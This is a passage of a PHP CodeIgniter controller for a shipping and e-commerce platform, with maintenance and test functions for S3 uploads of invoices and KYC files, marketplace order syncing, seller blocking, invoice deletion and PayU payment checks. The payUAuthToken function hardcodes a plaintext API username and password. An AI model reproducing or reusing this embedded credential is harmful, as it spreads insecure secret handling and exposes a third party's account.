    //       echo "ID: ".$allcustomerList->id."successfully Added"."<br>";
    // }
    // else{
    //     echo "ID: ".$allcustomerList->id."Allready Updated"."<br>";  
    // }

    
}


    function amazon_fulfill($shipment_id = false)
    {
        $this->load->library('shipping_lib');
        if ($shipment_id)
        {           
            $this->shipping_lib->markChannelOrderFulfillAmazon($shipment_id);
            exit('--DONE--');
        }

        // $records = $this->shipping_lib->getFulfillData(25000);
        // if (!empty($records)) {
        //     echo count($records);
        //     foreach ($records as $record) {
        //         do_action('shipping.fullfillNew', $record->id);
        //     }
        // }
    }

    function fulfill_via_amazon($id = false)
    {
        if (!$id)
            return false;
        // do_action('shipping.fullfillAmazon', $id);
    }

    function s3_invoice_upload($limit = false){

        $this->load->library('s3');
        $this->load->library('invoice_lib');
        $limit = !empty($limit) ? $limit:5000;
        $allIncoices = $this->invoice_lib->getAllIncoice($limit);
      
        $upload_folder = "assets/invoices/invoice";
        $directory = 'assets/invoice/';

        foreach($allIncoices as $allIncoice){
            
            $pdf_file_name = $allIncoice->pdf_file;
            $file_info_pdf = $this->s3->amazonS3Upload($pdf_file_name, $directory . $pdf_file_name, $upload_folder);
    
            //unlink($directory . $pdf_file_name);

            $csv_file_name = $allIncoice->csv_file;
             $file_info_csv = $this->s3->amazonS3Upload($csv_file_name, $directory . $csv_file_name, $upload_folder);

            $this->invoice_lib->update($allIncoice->id,array('file_info_pdf' =>$file_info_pdf,'file_info_csv' =>$file_info_csv));
           
        }
    }

    function s3_cn_upload(){
         $this->load->library('s3');

         $this->load->library('invoice_lib');
              
        $allCns = $this->invoice_lib->getAllCn();
        //pr( $allCns ,1);
        $upload_folder = "assets/invoices/cn";
        $directory = 'assets/invoice/';

        foreach($allCns as $allCn){
            
            $pdf_file_name = $allCn->pdf_file;
           $file_info_pdf = $this->s3->amazonS3Upload($pdf_file_name, $directory . $pdf_file_name, $upload_folder);

            $csv_file_name = $allCn->csv_file;
            $file_info_csv = $this->s3->amazonS3Upload($csv_file_name, $directory . $csv_file_name, $upload_folder);

            
            $this->invoice_lib->update_credit_note($allCn->id,array('file_info_pdf' =>$file_info_pdf,'file_info_csv' =>$file_info_csv));
        }
    }

    function s3_seller_company_Cheque($company_type = false, $limit = false)
    {

        $this->load->library('s3');

        $this->load->library('admin/franchise_lib');
        $limit = !empty($limit) ? $limit : 5;
        $company_type = !empty($company_type) ? $company_type : 'cmp_chequeimg';
        $allCompanyCheques = $this->franchise_lib->getUnuploadFileComCheqe($company_type, $limit);
      
        foreach ($allCompanyCheques as $allCompanyCheque) {

            switch ($company_type) {
                case 'cmp_gstimg':
                    $upload_upload_path = 'assets/seller_company_gstimages/';
                    $upload_folder = "assets/seller_company_gstimages";
                    $file_name = $allCompanyCheque->cmp_gstimg;
                    break;
                case 'cmp_chequeimg':
                    $upload_upload_path = 'assets/seller_company_Cheque/';
                    $upload_folder = "assets/seller_company_Cheque";
                    $file_name = $allCompanyCheque->cmp_chequeimg;
                    break;
                case 'pancarddocumentimage':
                    $upload_upload_path = 'assets/kyc_document_panimage/';
                    $upload_folder = "assets/kyc_document_panimage";
                    $file_name = $allCompanyCheque->pancarddocumentimage;
                    break;
                case 'documentimage':
                    $upload_upload_path = 'assets/kyc_document/';
                    $upload_folder = "assets/kyc_document";
                    $file_name = $allCompanyCheque->documentimage;
                    break;
                case 'agreement_url':
                    $upload_upload_path = "assets/company_agreement/";
                    $upload_folder = "assets/company_agreement";
                    $file_name = $allCompanyCheque->agreement_url;
                    break;
                case 'cmp_logo':
                    $upload_upload_path = "assets/seller_company_logo/";
                    $upload_folder = "assets/seller_company_logo";
                    $file_name = $allCompanyCheque->cmp_logo;
                    break;
                default:

            }

            $file_info_pdf = $this->s3->amazonS3Upload($file_name, $upload_upload_path . $file_name, $upload_folder);
          
            $update_file = array(
                $company_type  => $file_info_pdf,
            );
           
            $this->db->where('id', $allCompanyCheque->id);
            $this->db->set($update_file);
            $this->db->update('company_details');
        }

        pr($allCompanyCheques, 1);
    }



    function addCarrier_amazon($id = false)
    {

        $users = $this->channels_lib->getUserIdByChannelId($id);
        // pr($users,1);
        $user = $this->user_lib->getByID($users->user_id);

        if ($user->is_franchise == 'yes') {
            $this->load->library('courier_lib');
            $couriers = $this->courier_lib->getByUserIdAndType(6046);

            foreach ($couriers as $courier) {
                $config['channel_id'] = $users->id;
                $config['mode'] = 'franchise';
                $config['courier'][] = $courier;
            }

        } else {

            $config['channel_id'] = $users->id;
            $config['mode'] = 'ecom';
            //  $config['courier'][] = $courier;
        }


        // pr($config,1);
        $this->load->library('channels/amazon', $config);
        $this->amazon->addCarrier($id);

    }



    function s3_seller_guarantee()
    {

        $this->load->library('s3');

        $this->load->library('admin/franchise_lib');
        $allGuarantees = $this->franchise_lib->getUnuploadFileGuarantee();
       
        foreach ($allGuarantees as $allGuarantee) {

            $upload_upload_path = "assets/seller_upload_guarentee_docs/";
            $upload_folder = "assets/seller_upload_guarentee_docs";
            $file_name = $allGuarantee->file_name;
         
            $file_info_pdf = $this->s3->amazonS3Upload($file_name, $upload_upload_path . $file_name, $upload_folder);

            $update_file = array(
                'file_name'  => $file_info_pdf,
            );
           
            $this->db->where('id', $allGuarantee->id);
            $this->db->set($update_file);
            $this->db->update('guarentee_docs');
            pr($allGuarantee,1);
        }


        pr($allGuarantees, 1);
    }



   function getStateByPincode($limit = false){

    $this->load->library('warehouse_lib');
    $limit = !empty($limit) ? $limit : 1000;

    $warehouseData = $this->warehouse_lib->getWarehouseLists($limit);
    foreach($warehouseData as $value){
       

      
        $curl = curl_init();

        curl_setopt_array($curl, array(
          CURLOPT_URL => 'https://api.postalpincode.in/pincode/'.$value->zip,
          CURLOPT_RETURNTRANSFER => true,
          CURLOPT_ENCODING => '',
          CURLOPT_MAXREDIRS => 10,
          CURLOPT_TIMEOUT => 0,
          CURLOPT_FOLLOWLOCATION => true,
          CURLOPT_HTTP_VERSION => CURL_HTTP_VERSION_1_1,
          CURLOPT_CUSTOMREQUEST => 'GET',
        ));
        
        $response = curl_exec($curl);
        
        $err = curl_error($curl);
        curl_close($curl);

        $response = json_decode($response);
        if($response[0]->Status =='Success'){

            $billArr = array(
                'billing_state'  => $response[0]->PostOffice[0]->State,
            );

            $warehouseData = $this->warehouse_lib->update($value->id,$billArr);
        }
       

    }

   }

   function getUsersToPayAmount(){

    $this->db->select('i.id, i.user_id, i.total_amount, i.month,i.first_day_month, i.last_day_month,u.recharge_total_amount,u.wallet_limit,iuw.wallet_balance');

    // $this->db->where_in('i.user_id', array('6046','61706','61725'));
 //   $this->db->where('iuw.wallet_balance!=', '0');
    $this->db->where('iuw.wallet_balance <', '0');
    $this->db->join('users as u', 'u.id = i.user_id', 'left');
    $this->db->join('invoice_user_wallet as iuw', 'iuw.user_id = i.user_id', 'left');

    $this->db->order_by('i.id', 'desc');
       

    $result_sets = $this->db->get('invoice as i')->result();
    // print_r($this->db->last_query());  die;

        if (count($result_sets) > 0) {

            $invoiceBlockData = [];
            foreach ($result_sets as $key => $result_sets_invoices) {
                $invoiceBlockData[$result_sets_invoices->user_id][] = $result_sets_invoices;
            }

            foreach ($invoiceBlockData as $result_set_sellers) {
    
                foreach ($result_set_sellers as $i_h => $result_set) {
    // pr($result_set,1);
                
                    if ($i_h == 0) {
                        
                        $topay_amount = abs($result_set->wallet_balance) - $result_set->recharge_total_amount;

                    } else {
                        $topay_amount = $topay_amount - $result_set_sellers[$i_h - 1]->total_amount;
                    }

                  

                    $save = array(
                        'user_id' => $result_set->user_id,
                        'invoice_id' => $result_set->id,
                        'invoice_amount' => $result_set->total_amount,
                        // 'wallet_balance' => $result_set->wallet_balance,
                        'wallet_balance' => $topay_amount,
                        'total_recharge' => $result_set->recharge_total_amount,
                        'created_at' => date("Y-m-d H:i:s"),
                        'month' => $result_set->month,
                        'first_day_month' => $result_set->first_day_month,
                        'last_day_month' => $result_set->last_day_month
                    );

                    if (empty($save))
                        return false;

                    $this->db->insert('invoice_topay_log',$save);

                    if ($topay_amount <= 0)
                        break;
                }
              

            }


            echo "ok";
            

        }

}


// invoice block

        function invoice_blocked_by_seller($user_id = false){

            $day = date('d');

            if($day < 15){
                $month = date('M Y', strtotime("last day of -2 month"));
                // $last_date = strtotime("last day of previous  month",mktime(23,59,59)); 
                $last_date = strtotime("last day of -2 month", mktime(23,59,59)); 
                $everyMonth16Date = strtotime(date('Y-m-16 00:00:00',$last_date));
                $start_date = $everyMonth16Date;
                $end_date =  $last_date;
            }else{
                $month = date('M Y', strtotime("last month"));
                $start_date = strtotime("first day of last month midnight");
                $end_date = strtotime('+14 days 23:59:59',$start_date);

            }
            // echo "---month----".$month."----start_date--".$start_date."-------end_date----".$end_date;
            $this->load->library('invoice_lib');
            $this->load->library('user_lib');
            $getInvoiceLogs = $this->invoice_lib->getAllUserByInvoiceMonth($user_id,$month,$start_date,$end_date);
            // pr($getInvoiceLogs,1);
            foreach($getInvoiceLogs as $getInvoiceLog){
            
                if($getInvoiceLog->wallet_balance > 0)
                    false;

                if($getInvoiceLog->month == $month)
                    false;
                
        
                $save = array('block_status' => 1);
                $this->user_lib->update($getInvoiceLog->user_id,$save);
            
            }

            echo "block user updated";
        }
        

        function amazonFulfillConfirmOrder($shipment_id = false)
        {
            $this->load->library('shipping_lib');
            if ($shipment_id)
            {           
                $this->shipping_lib->fulfillAmazonConfirmOrder($shipment_id);
                exit('--DONE--');
            }
        }
        function shopify_fulfillment_test($id)
        {
           // echo "sdfgsdgsd";
           
            do_action('shipping.fullfillShopify', $id);
           // $this->CI->load->library('channels_lib');
            // $channel = $this->CI->channels_lib->getByID($order->channel_id);
            // if(!empty($channel) && (strtolower($channel->channel) == 'amazon')){
            //     do_action('shipping.fullfillAmazon', $shipment->id);
            // }
            // else if(!empty($channel) && (strtolower($channel->channel) == 'shopify')){
            //     do_action('shipping.fullfillShopify', $shipment->id);
            // }
        }
        
        
        // Fetch Amazon Order by Date Functionality
        function insert_order_manualy($channel_id = false, $start_date, $end_date)
        {
            $this->load->library('orders_lib');
            $start_date = date('Y-m-d h:i:s', strtotime($start_date));
            $end_date = date('Y-m-d h:i:s', strtotime($end_date));
            $this->orders_lib->webhookordersamazon($channel_id,$start_date,$end_date);
        }
        function shopify_status(){
            $this->load->library('channels/shopify');
            $order_id="5419939954846";
            $channel_id="3180";
            $status="delivered";
            //echo "DAsdasda";
            //die();
            $shopify = new Shopify(array('channel_id' => $channel_id));
            $shopify->shopify_ship_status_update($order_id,$status);
        }
        function shopify_ship_status(){
            $order_id="5419939954846";
            $channel_id="3180";
            $status="exception";
            do_action('shopify.status',array("order_id"=>$order_id,"status"=>array("ship_status"=>$status,"channel_id"=>$channel_id)));
        }
        function shopify_tracking_test($awb){
            $this->load->library('channels/shopify');
            $this->load->library('shipping_lib');
            $shipment_details=$this->shipping_lib->getByAWB($awb);
            //pr($shipment_details,1);
            $this->load->library('orders_lib');
            $order_details=$this->orders_lib->getById($shipment_details->order_id);
            $this->load->library('channels_lib');
            $channel = $this->channels_lib->getByID($order_details->channel_id);
           // pr($order_details,1);
           $api_order_id=$order_details->api_order_id;
            $channel_id=$order_details->channel_id;
            $status=$shipment_details->ship_status;
            echo "status=".$status."</br>";
            echo "api_order_id=".$api_order_id."</br>";
            echo "channel_id=".$channel_id."</br>";
           $status_array = array('in transit','out for delivery', 'delivered','exception','pending pickup');
           if(!empty($channel) && ($channel->channel=='shopify') && (in_array($shipment_details->ship_status, $status_array)) && !empty($channel_id) && !empty($api_order_id))
            {
                $shopify = new Shopify(array('channel_id' => $channel_id));
                $status_updated=$shopify->shopify_ship_status_update($api_order_id,$status);
                if($status_updated)
                    echo "Shopify Tracking  updated";
                else
                    echo "Shopify Tracking Not updated";
    
             }
             else
             {
               echo "INvalid data";
               
             }
        }
    
       function shopify_queue_tracking($awb_no){
         $this->load->library('shipping_lib');
         $shipment = $this->shipping_lib->getByAWB($awb_no);
        
         $this->load->library('orders_lib');
         $order = $this->orders_lib->getByID($shipment->order_id);
         
         $this->shipping_lib->shopify_tracking($shipment, $order);
    
       }
    
    
       function manually_woocommerce_orders($channel_id = false, $page)
       {
           $this->load->library('channels_lib');
           if (!$channel = $this->channels_lib->getByID($channel_id))
           
           return false;
           
           $config = array(
               'channel_id' => $channel_id
           );
           $load_name = 'woocommerce_' . $channel_id;
           $this->load->library('channels/woocommerce', $config, $load_name);
           $orders = $this->{$load_name}->manuallyfetchUnshippedOrders(100, $page);
           if (!empty($orders))
           {
               foreach ($orders as $order)
               {
                   $order['channel_id'] = $channel_id;
                   $order['user_id'] = $channel->user_id;
                   $order_status = $order['status'];
                   unset($order['status']); // remove status from array
                   $this->load->library('orders_lib');
                   $existing = $this->orders_lib->getByChannelOrderID($channel_id, $order['api_order_id']);
                   //pr($existing);die;
                   if (empty($existing))
                   {
                       if ($order_status != 'cancelled')
                       {
                           $order_id = $this->orders_lib->insertOrder($order);
                           do_action('orders.new', $order_id);
                           if (!empty($order['checkout_id']))
                           {
                               do_action('checkout.complete', $order['checkout_id']);
                           }
                       }
                   }
                   else
                   {
                       $update = array();
                       if ($order_status == 'cancelled')
                       {
                           $update = array(
                               'fulfillment_status' => 'cancelled',
                           );
                           $this->update($existing->id, $update);
                           do_action('order.channel_cancelled', $existing->id);
                       }
                       else
                       {
                           $update = array(
                               'order_tags' => !empty($order['order_tags']) ? $order['order_tags'] : '',
                           );
                           if ($existing->fulfillment_status == 'new')
                           {
                               $update = array(
                                   'order_amount' => !empty($order['order_amount']) ? $order['order_amount'] : '',
                                   'tax_amount' => !empty($order['tax_amount']) ? $order['tax_amount'] : '',
                                   'shipping_charges' => !empty($order['shipping_charges']) ? $order['shipping_charges'] : '',
                                   'discount' => !empty($order['discount']) ? $order['discount'] : '',
                                   'collectable_amount' => !empty($order['collectable_amount']) ? $order['collectable_amount'] : '',
                                   'shipping_fname' => !empty($order['shipping_fname']) ? $order['shipping_fname'] : '',
                                   'shipping_company_name' => !empty($order['shipping_company_name']) ? $order['shipping_company_name'] : '',
                                   'shipping_lname' => !empty($order['shipping_lname']) ? $order['shipping_lname'] : '',
                                   'shipping_address' => !empty($order['shipping_address']) ? $order['shipping_address'] : '',
                                   'shipping_address_2' => !empty($order['shipping_address_2']) ? $order['shipping_address_2'] : '',
                                   'shipping_phone' => !empty($order['shipping_phone']) ? $order['shipping_phone'] : '',
                                   'shipping_city' => !empty($order['shipping_city']) ? $order['shipping_city'] : '',
                                   'shipping_state' => !empty($order['shipping_state']) ? $order['shipping_state'] : '',
                                   'shipping_country' => !empty($order['shipping_country']) ? $order['shipping_country'] : '',
                                   'shipping_zip' => !empty($order['shipping_zip']) ? $order['shipping_zip'] : '',
                                   'package_weight' => !empty($order['package_weight']) ? $order['package_weight'] : '',
                                   'order_tags' => !empty($order['order_tags']) ? $order['order_tags'] : '',
                               );
                               if (strtolower($channel->channel) == 'woocommerce') {
                                   $update['products'] = $order['products'];
                               }
                           }
                           $this->orders_lib->insertOrder($update, $existing->id);
                       }
                   }
               }
           }
       }


       function state_wise_create_invoice_first_cycle($user_id = false)
       {
           $this->load->library('admin/user_lib');
           $sellers = $this->user_lib->getUserListForFranchiseInvoice($user_id);
          
           foreach ($sellers as $seller) {
   
               $invoice = new State_wise_generate_invoice_first(array('user_id' => $seller->id));
               $invoice->generateInvoiceForUser();
   
               // do_action('invoice.fr_generate', $seller->id);
           }
       }


           // shopify Singal Order Fetching
    function fetch_single_orders($channel_id = false, $order_id = false)
    {
        $this->load->library('orders_lib');
        $this->orders_lib->fetchSingleOrder($channel_id, $order_id);
    }

    // invoice delete function
    function invoiceDeleteByUser($type ='invoice', $user_id = false, $day= false, $invoice_no =false){
        $this->load->library('invoice_lib');
        

            $day = ($day) ? $day : date('d'); 
            if(!$user_id && !$day){
                echo "seller id and month is required"; 
                die; 
            }

            if ($day < 15) {
                $month = date('M Y', strtotime("last month"));
                $last_date = strtotime("last day of last month", mktime(23, 59, 59));
                $everyMonth16Date = strtotime(date('Y-m-16 00:00:00', $last_date));
                $start_date = $everyMonth16Date;
                $end_date = $last_date;
            } else {
                $month = date('M Y', strtotime("this month"));
                $start_date = strtotime("first day of this month midnight");
                $end_date = strtotime('+14 days 23:59:59', $start_date);
            }

        switch ($type) {
            case 'invoice':
                 $getInvoices = $this->invoice_lib->getInvoiceData($user_id, $start_date, $end_date,$month, $invoice_no);
               
                 foreach($getInvoices as $invoice){
                    $this->invoice_lib->deleteInvoiceData($invoice->id,$type);
                 }
                 $this->invoice_lib->getInvoiceDelete($user_id, $start_date, $end_date,$month, $invoice_no);
                 echo "invoice";
                 break;
            case 'credit':
                $getInvoices = $this->invoice_lib->getCreditNoteData($user_id, $start_date, $end_date,$month, $invoice_no);
                foreach($getInvoices as $invoice){
                    $this->invoice_lib->deleteInvoiceData($invoice->id,$type);
                }
                $this->invoice_lib->getCreditNoteDelete($user_id, $start_date, $end_date,$month, $invoice_no);
                echo $type;
                break;
            }

    }

    function mq_check()
    {
        $this->load->config('events');
        pr($this->config->item('rabbitmq'));
        exit('queue config');
    }

   function shiptest()
   {
       $this->load->library('orders_lib');
       $this->orders_lib->franchiseOrderShipmentBulkOrders();
   }

   function awb_test()
   {
    $this->load->library('shipping_lib');
       $this->shipping_lib->generate_awb('7952071');
   }
    // shopify page by fetch 
   function shopify_latst_order_per($channel_id = false, $is_debug = false, $page = 0)
    {
        if (!$channel_id)
            return false;

        $config = array(
            'channel_id' => $channel_id
        );

        $this->load->library('channels/shopify');
        $shopify = new Shopify($config);
        $nextlink = '';
        for ($i = 0; $i < $page; $i++) {
            $orders = $shopify->fetchUnshippedOrdersPaginate(250, $nextlink, $is_debug);
            sleep(2);
            if (!empty($orders)) {
                $nextlink = $orders;
            } else {
                break;
            }
        }
        pr($orders);
        echo "<br>";
    }

    // epoach order fetch in shopify order
    function shopify_orders($channel_id = false,$start_date, $end_date)
    {
        
        $config = array(
            'channel_id' => $channel_id
        );
        $load_name = 'shopify_' . $channel_id;
        $this->load->library('channels/shopify', $config, $load_name);
        $start_date = date('Y-m-d h:i:s', $start_date);
        $end_date = date('Y-m-d h:i:s', $end_date);
        $orders = $this->{$load_name}->fetchUnshippedOrders_new(250, $start_date, $end_date);
        if($orders)
        {
            $this->load->library('orders_lib');
            //fetch tracking history
            $this->orders_lib->webhookOrders($channel_id,$orders,false,false,true);
        }
        
        
        echo $this->{$load_name}->get_error();
    }

    function mark_payu_paid($payment_id)
    {
        if(!$payment_id)
            return false;

        $this->load->library('payment_lib');
        $payment = $this->payment_lib->getByID($payment_id);
        
        if(empty($payment) || ($payment->gateway != 'payu') || ($payment->paid == '1'))
            return false;
    

        if(!$res = $this->payuPaymentStatus($payment->user_id, $payment->gateway_order_id))
            return false;

        $this->payment_lib->insertPayuLogs([
            'user_id' => $payment->user_id,
            'function_name' => 'mark_payu_paid',
            'response' => json_encode($res)
        ]);


        if($res['payment_status'] != "Success")
            return false;

        $this->payment_lib->markAsPaymentreceivedPayu($payment_id, $res['payment_id'], $payment->amount);
        exit('--done--');
        
    }

    function payuPaymentStatus($user_id=false, $order_id=false) {

        if(!$user_id && !$order_id)
            return false;

        $token=$this->payUAuthToken();
        if(!empty($token)) {
            $data=array(
                "gateway" => "payu",
                "seller_id"=> $user_id,
                "order_id" => $order_id
            );
      
            $curl = curl_init();

            curl_setopt_array($curl, array(
            CURLOPT_URL => 'https://xbpanelpayu.xpressbees.com/api/v1/payment/status',
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_ENCODING => '',
            CURLOPT_MAXREDIRS => 10,
            CURLOPT_TIMEOUT => 0,
            CURLOPT_FOLLOWLOCATION => true,
            CURLOPT_HTTP_VERSION => CURL_HTTP_VERSION_1_1,
            CURLOPT_CUSTOMREQUEST => 'POST',
            CURLOPT_POSTFIELDS =>json_encode($data),
            CURLOPT_HTTPHEADER => array(
                'Content-Type: application/json',
                'Authorization: Bearer '.$token
            ),
            ));

            $response = curl_exec($curl);

            curl_close($curl);
            $res = json_decode($response, true);
            if($res['code']=='200' && !empty($res['data']) ){
                return $res['data'];
            }else{
                return false;
            }
        } else {
            return false;
        }
    }

    function payUAuthToken(){
        $curl = curl_init();

        curl_setopt_array($curl, array(
        CURLOPT_URL => 'https://xbpanelpayu.xpressbees.com/api/v1/user/generate-token',
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_ENCODING => '',
        CURLOPT_MAXREDIRS => 10,
        CURLOPT_TIMEOUT => 0,
        CURLOPT_FOLLOWLOCATION => true,
        CURLOPT_HTTP_VERSION => CURL_HTTP_VERSION_1_1,
        CURLOPT_CUSTOMREQUEST => 'POST',
        CURLOPT_POSTFIELDS =>'{
            "username": "xb_franchise",
            "password": "SdfqaxKgthu44G"
        }',
        CURLOPT_HTTPHEADER => array(
            'Content-Type: application/json'
        ),
        ));

        $response = curl_exec($curl);
  
        curl_close($curl);
        $res = json_decode($response,true);
       
        if($res['status']==true && !empty ($res['data'])){
            return $res['data']['data'];
        }else{
            return false;
        }
    }


    function state_wise_create_invoice_test($user_id = false,$stdate,$eddate)
    {
        $this->load->library('admin/user_lib');
        $sellers = $this->user_lib->getUserListForFranchiseInvoice($user_id);       
        foreach ($sellers as $seller) {
            $invoice = new State_wise_generate_invoice(array('user_id' => $seller->id));
            $invoice->generateInvoiceForUser_test($stdate,$eddate);
        }
    }
    
    function webhook_trk($tracking_id =  false){

        $this->load->library('tracking_dump_lib');

        $this->tracking_dump_lib->processDumpTracking($tracking_id);
    }
    
    function check_shopify_order_data($shipment_id = false)
    {
        $this->load->library('orders_lib');
        // $orders = $this->orders_lib->check_shopify_order_data($shipment_id);
        // pr([1,$orders],true);
        $orders = $this->orders_lib->check_shopify_order_data(5795754);
        pr([1,$orders],true);
    }
}
